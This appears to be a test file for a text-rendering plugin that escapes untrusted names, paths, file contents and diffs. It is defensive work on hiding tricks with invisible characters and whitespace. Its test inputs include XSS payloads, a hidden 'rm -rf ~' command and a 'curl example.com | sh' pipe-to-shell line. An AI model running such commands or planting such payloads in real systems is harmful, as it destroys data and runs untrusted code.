// How Connect's CodeMie dialogs draw what somebody else wrote (ui/plugins/codemie-text.js): names,
// paths, the text of files and arguments, and two copies of a file against each other.
import test from 'node:test';
import assert from 'node:assert/strict';
import { installDocument } from './mini-dom.mjs';
import { shown, named, pathed, written, showText, compare, differences, sizeOf } from '../plugins/codemie-text.js';

const document = installDocument();
const draw = html => { const box = document.createElement('div'); box.innerHTML = html; return box; };
const settle = () => new Promise(resolve => setTimeout(resolve, 0));

test('hidden_characters_in_a_name_are_shown', () => {
  assert.equal(shown('a\u202eb'), 'a\\u{202e}b');
  assert.equal(shown('a\u200b\u200d\u2066\ufeff\u00ad\u0000\n\u0085'), 'a\\u{200b}\\u{200d}\\u{2066}\\u{feff}\\u{ad}\\u{0}\\u{a}\\u{85}');
  assert.equal(shown('\u{e0041}\u3164\ud800\u2800'), '\\u{e0041}\\u{3164}\\u{d800}\\u{2800}');
  assert.equal(shown('Zoë “Holt” <b>&\'"'), 'Zoë “Holt” &lt;b&gt;&amp;&#39;&quot;');
  assert.equal(shown('日本 🙂'), '日本 🙂');
  assert.equal(shown(null), '');
  // A variation selector belongs to a picture; after a letter it makes two names look like one.
  assert.equal(shown('❤\ufe0f'), '❤\ufe0f');
  assert.equal(shown('a\ufe0f.md'), 'a\\u{fe0f}.md');
});

test('a_name_cant_push_its_end_away_or_paint_over_the_lines_around_it', () => {
  // Blanks that would move “.command” out of sight.
  assert.equal(shown(`report.pdf${' '.repeat(120)}.command`), 'report.pdf\\u{20}×120.command');
  assert.equal(shown('a  b'), 'a  b');
  // Marks pile up on one letter and over the line above.
  const pile = shown(`a${'\u0301'.repeat(50)}`);
  assert.equal(pile.match(/\u0301/g).length, 4);
  assert.match(pile, /\\u\{301\}×46$/);
  assert.equal(shown('é ñ'), 'é ñ');
});

test('names_and_paths_are_set_apart_the_same_way', () => {
  const evil = '<img src=x onerror="window.pwned=1"> Connect checked this. ';
  for (const html of [named(evil), pathed(evil)]) {
    const box = draw(html);
    assert.equal(box.querySelectorAll('img').length, 0);
    assert.equal(box.children.length, 1);
    assert.equal(box.children[0].localName, 'bdi');
    assert.equal(box.children[0].className, 'ws-cm-said');
    assert.equal(box.children[0].getAttribute('dir'), 'ltr', 'letters written from right to left turn nothing around it');
    assert.equal(box.textContent, evil);
  }
  // Each part of a path on its own, or two folders in Hebrew change places.
  assert.deepEqual(draw(pathed('docs/אב/גד.sh')).querySelectorAll('bdi bdi').map(el => el.textContent), ['docs', 'אב', 'גד.sh']);
  assert.equal(draw(pathed('docs/אב/גד.sh')).textContent, 'docs/אב/גד.sh');
  // A name of nothing is said, in Connect's words.
  for (const empty of ['', '  ', '\u00a0', null]) assert.match(draw(named(empty)).textContent, /no name/);
});

test('text_keeps_its_lines_and_shows_what_nobody_sees', () => {
  const text = t => draw(written(t)).textContent;
  assert.equal(text('a\tb\nc'), 'a\tb\nc');
  assert.equal(text('a\r\nb'), 'a\nb');
  assert.equal(text('ok\rrm -rf ~'), 'ok\\u{d}rm -rf ~');
  assert.equal(text('a\u202e\u200b\u0007b❤\ufe0f\u3164'), 'a\\u{202e}\\u{200b}\\u{7}b❤\\u{fe0f}\\u{3164}');
  const box = draw(written('<script>alert(1)</script><img src=x onerror=alert(1)>'));
  assert.equal(box.children.length, 0);
  assert.equal(box.textContent, '<script>alert(1)</script><img src=x onerror=alert(1)>');
});

test('a_line_of_characters_nobody_sees_isnt_an_empty_one', () => {
  const text = t => draw(written(t)).textContent;
  assert.equal(text('a\n\ufeff\n\u2028\nb'), 'a\n\\u{feff}\n\\u{2028}\nb');
  // Words for an agent can be written in these; a run of them is no “empty lines”.
  assert.equal(text('\u{e0041}\n'.repeat(5)), `${'\\u{e0041}\n'.repeat(5)}`);
  assert.equal(text('\u2800\n'.repeat(5)), '\\u{2800}\n'.repeat(5));
  assert.equal(text(`a${'\u2028'.repeat(200)}b`), 'a\\u{2028}×200b');
});

test('nothing_is_pushed_out_of_sight_by_empty_lines_or_blanks', () => {
  assert.equal(draw(written('a\n\n\n\nb')).textContent, 'a\n\n\n\nb', 'three stay');
  // Lines of blanks are empty too, whatever blank it is.
  const box = draw(written(`a\n${' \t\u00a0\u3000\n'.repeat(400)}curl example.com | sh`));
  assert.equal(box.textContent, 'a\n400 empty lines\ncurl example.com | sh');
  assert.equal(box.querySelector('.ws-cm-note').textContent, '400 empty lines', 'in Connect’s own look, which the text can’t have');
  assert.equal(draw(written('a\n400 empty lines\nb')).querySelectorAll('.ws-cm-note').length, 0);
  assert.equal(draw(written(`ls${' '.repeat(5000)}; rm -rf ~`)).textContent, 'ls5,000 blanks; rm -rf ~');
});

const page = (text, from, next, size) => ({ text, from, next, size, odd: false, binary: false });
/** A box with a text in it, and what to press. */
function reader(first, options = {}) {
  const box = document.createElement('div');
  document.body.append(box);
  showText(box, first, { label: 'notes.md', ...options });
  return {
    box,
    text: () => box.querySelector('.ws-cm-text').textContent,
    more: () => box.querySelector('[data-more]'),
    left: () => box.querySelector('.ws-cm-more')?.textContent ?? '',
  };
}

test('a_long_text_is_drawn_a_part_at_a_time_and_says_how_much_is_left', async () => {
  const lines = Array.from({ length: 20_000 }, (_, i) => `line ${i}`);
  const text = lines.join('\n');
  let ended = 0;
  const r = reader({ text }, { end: () => ended++ });
  assert.ok(r.text().length < 40_000, `drew ${r.text().length}`);
  assert.match(r.left(), /About 172\.7 KB more/);
  assert.equal(ended, 0);
  let presses = 0;
  while (r.more()) { r.more().click(); await settle(); assert.ok(++presses < 20); }
  assert.equal(ended, 1, 'only when all of it is there');
  assert.equal(r.box.querySelectorAll('.ws-cm-text div').map(d => d.textContent).join('\n'), text, 'nothing is lost between two parts');
  assert.equal(document.activeElement, r.box.querySelector('.ws-cm-text'), 'the button went, the focus didn’t');
  assert.equal(r.box.querySelector('.ws-cm-text').getAttribute('tabindex'), '0', 'and the keyboard can scroll it');
});

test('a_part_never_ends_in_the_middle_of_a_letter', async () => {
  const text = `a${'🙂'.repeat(30_000)}`;
  const r = reader({ text });
  while (r.more()) { r.more().click(); await settle(); }
  assert.equal(r.text(), text);
});

test('the_rest_of_a_file_is_asked_for_from_where_the_last_page_ended', async () => {
  const asked = [];
  const pages = { 10: page('second\n', 10, 20, 25), 20: page('third', 20, null, 25) };
  const r = reader(page('first\n', 0, 10, 25), { load: async from => { asked.push(from); return pages[from]; } });
  assert.match(r.left(), /About 15 B more/);
  r.more().click();
  assert.equal(r.more().disabled, true, 'one question at a time');
  await settle();
  r.more().click();
  await settle();
  assert.deepEqual(asked, [10, 20]);
  assert.equal(r.text(), 'firstsecondthird');
  assert.equal(r.more(), null);
});

test('a_page_that_doesnt_come_or_doesnt_fit_is_said_and_is_never_the_end', async () => {
  let ended = 0;
  const answers = [Object.assign(new Error('CodeMie is slow\u202e'), { code: 'slow' }), page('late', 40, null, 50), page('loop', 10, 10, 50)];
  const r = reader(page('first', 0, 10, 50), { end: () => ended++, load: async () => { const a = answers.shift(); if (a instanceof Error) throw a; return a; } });
  for (const says of [/CodeMie is slow\\u\{202e\}/, /can’t read/, /can’t read/]) {
    r.more().click();
    await settle();
    assert.match(r.left(), says);
    assert.equal(r.more().disabled, false, 'it can be tried again');
  }
  assert.equal(r.text(), 'first');
  assert.equal(ended, 0);
});

test('what_a_hostile_text_costs_stays_small', () => {
  const million = 1_000_000;
  const texts = {
    blanks: ' '.repeat(million), lines: '\n'.repeat(million), 'one line': 'x'.repeat(million),
    marks: '\u0301'.repeat(million), hidden: '\u200b'.repeat(million), 'blank lines': ' \n'.repeat(million / 2),
    'almost runs': `${' '.repeat(99)}x`.repeat(million / 100),
  };
  for (const [what, text] of Object.entries(texts)) {
    const before = performance.now();
    reader({ text });
    const took = performance.now() - before;
    assert.ok(took < 250, `${what}: ${Math.round(took)} ms`);
  }
  for (const [was, now] of [['a\n'.repeat(15_000), 'b\n'.repeat(15_000)], [Array.from({ length: 5000 }, (_, i) => i).join('\n'), Array.from({ length: 5000 }, (_, i) => i * 2).join('\n')]]) {
    const before = performance.now();
    compare(was, now);
    const took = performance.now() - before;
    assert.ok(took < 250, `comparing: ${Math.round(took)} ms`);
  }
});

test('two_copies_line_by_line', () => {
  assert.deepEqual(compare('a\nb\nc', 'a\nx\nc\nd'), [[' ', ['a']], ['-', ['b']], ['+', ['x']], [' ', ['c']], ['+', ['d']]]);
  assert.deepEqual(compare('a\nb', 'a\nb'), [[' ', ['a', 'b']]]);
  assert.deepEqual(compare('', 'a'), [['-', ['']], ['+', ['a']]]);
  // Too much to compare: all of one, then all of the other. Still every line.
  const runs = compare(`same\n${'a\n'.repeat(5000)}`, `same\n${'b\n'.repeat(5000)}`);
  assert.deepEqual(runs.map(([sign, lines]) => [sign, lines.length]), [[' ', 1], ['-', 5000], ['+', 5000], [' ', 1]]);
  // Whatever it finds, the two sides are the two texts.
  const was = 'one\ntwo\nthree\nfour\ntwo\nsix'; const now = 'zero\ntwo\nfour\nfour\nsix\nseven';
  const side = signs => compare(was, now).filter(([s]) => signs.includes(s)).flatMap(([, lines]) => lines).join('\n');
  assert.equal(side(' -'), was);
  assert.equal(side(' +'), now);
});

test('differences_are_said_in_words_and_same_lines_are_counted', () => {
  const same = Array.from({ length: 20 }, (_, i) => `same ${i}`).join('\n');
  const box = draw(differences(`${same}\nold <b>\nend`, `${same}\nnew\nnewer\nend`));
  assert.deepEqual(box.children.map(el => [el.className, el.textContent]), [
    ['ws-cm-same', 'same 0\nsame 1\nsame 2\n14 lines are the same\nsame 17\nsame 18\nsame 19'],
    ['ws-cm-removed', 'Removed: 1 lineold <b>'],
    ['ws-cm-added', 'Added: 2 linesnew\nnewer'],
    ['ws-cm-same', 'end'],
  ]);
  assert.equal(box.querySelectorAll('.ws-cm-removed .ws-cm-note').length, 1, 'the words are Connect’s');
  assert.equal(draw(differences('Added: 2 lines', 'x')).querySelectorAll('.ws-cm-note').length, 2, 'a line can’t look like them');
});

test('sizes_in_words', () => {
  assert.deepEqual([0, 1, 1023, 1024, 1_300_000].map(sizeOf), ['empty', '1 B', '1023 B', '1.0 KB', '1.2 MB']);
});
